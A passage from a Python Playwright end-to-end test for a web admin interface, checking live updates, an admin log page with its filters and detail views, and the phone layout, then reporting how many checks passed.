        held = await owner.evaluate("() => [window.kept.length, window.kept.filter((b) => b.isConnected).length]")
        check("every button is the same button after the page has asked the hub twice", held[0] > 5 and held[0] == held[1], str(held))
        r = await admin("/admin/api/person", {"name": "Late Arrival"})
        try:
            await owner.locator("#people .item h3", has_text="Late Arrival").wait_for(timeout=10000); ok = True
        except Exception: ok = False
        check("and a change made somewhere else still arrives by itself", r.get("ok") is True and ok, str(r))

        # Team's own story, a hundred checks at a desk and at a phone, lives with Team in the store
        # (plugins/team/team_browser_test.py) and is run against every change here by the checks.


        # The log, where a superuser reads what happened. By now a great deal has.
        phone_size = owner.viewport_size
        await owner.set_viewport_size({"width": 1280, "height": 900})
        await owner.goto(base + "/admin"); await owner.locator("#homeLogLines a").first.wait_for()
        check("Home shows the last few things that happened, and the way to the rest", await owner.locator("#homeLogLines a").count() == 6 and await owner.locator("#homeLog a", has_text="View log").is_visible())
        # The page says which address its lines answer, so a check never reads the lines of the one before.
        async def log_shows(search):
            await owner.wait_for_function("(s) => location.search === s && document.getElementById('secLog').dataset.shows === s", arg=search)
        await owner.locator("#homeLog a", has_text="View log").click(); await log_shows("")
        check("the log is part of Home, at an address of its own", owner.url.endswith("/admin/log") and await places_shown() == ["log"] and await owner.title() == "Log | Skillfully" and await owner.locator("#places a[aria-current]").inner_text() == "Home", owner.url)
        said = await owner.locator(".logline b").all_inner_texts()
        check("each entry is a line of words, newest first, and a request is one line: what became of it", len(said) == 50 and "Requested" not in said and "Changed" in said and await owner.locator(".logday").first.inner_text() == "Today" and await owner.locator("#logOlder").is_visible(), str(said[:6]))
        # Found by its place in the log: newer entries can arrive above it while this goes on.
        seq = await owner.locator(".logline", has=owner.locator("b", has_text=re.compile(r"^Changed$"))).first.get_attribute("data-seq")
        changed = owner.locator(f".logline[data-seq='{seq}']")
        await changed.locator("summary").click()
        inside = await changed.locator(".logbody pre").inner_text()
        check("a line opens to the entry itself, as it was written", json.loads(inside).get("key") and "command.confirmed" in await changed.locator(".logbody dl").inner_text(), inside[:120])
        await owner.locator("#logOlder").click()
        for _ in range(40):
            if await owner.locator(".logline").count() > 50: break
            await owner.wait_for_timeout(100)
        check("older entries are added below, and an open line stays open", await owner.locator(".logline").count() > 50 and await changed.get_attribute("open") is not None, str(await owner.locator(".logline").count()))
        await changed.locator("a", has_text="Show this request").click(); await owner.wait_for_function("() => location.search.includes('trace=') && document.getElementById('secLog').dataset.shows === location.search")
        one = await owner.locator(".logline b").all_inner_texts()
        check("one request can be shown alone, with the asking and what became of it", "Requested" in one and "Changed" in one and len(one) <= 6 and "One request" in await owner.locator("#logOnly").inner_text(), str(one))
        await owner.locator("#logOnly button").click(); await log_shows("")
        await owner.get_by_role("button", name="Problems").click(); await log_shows("?kind=problems")
        lines, bad = await owner.locator(".logline").count(), await owner.locator(".logline.bad").count()
        check("it narrows to what went wrong, and the address says so", lines == bad and (lines > 0 or await owner.locator("#logNone").is_visible()) and await owner.get_by_role("button", name="Problems").get_attribute("aria-pressed") == "true", f"{lines} {bad}")
        await owner.go_back(); await log_shows("")
        await owner.locator("#logDevice").select_option("sim-switch"); await log_shows("?device=sim-switch")
        about = await owner.locator(".logline summary").all_inner_texts()
        check("and to one device", len(about) > 0 and all("Simulated switch" in a for a in about), str(about[:3]))
        if shots: await owner.screenshot(path=f"{shots}/40-log.png", full_page=True)
        await owner.set_viewport_size(phone_size); await owner.goto(base + "/admin/log"); await log_shows("")
        fits = await owner.evaluate("() => [document.documentElement.scrollWidth, document.documentElement.clientWidth]")
        check("on a phone a line is a few short rows and nothing runs off the side", fits[0] <= fits[1], str(fits))
        if shots: await owner.screenshot(path=f"{shots}/41-log-phone.png", full_page=True)

        check("no page errors", not unexpected, "; ".join(unexpected))
        await b.close()

asyncio.run(main())
print(f"\n{sum(results)} of {len(results)} checks passed")
sys.exit(0 if all(results) else 1)
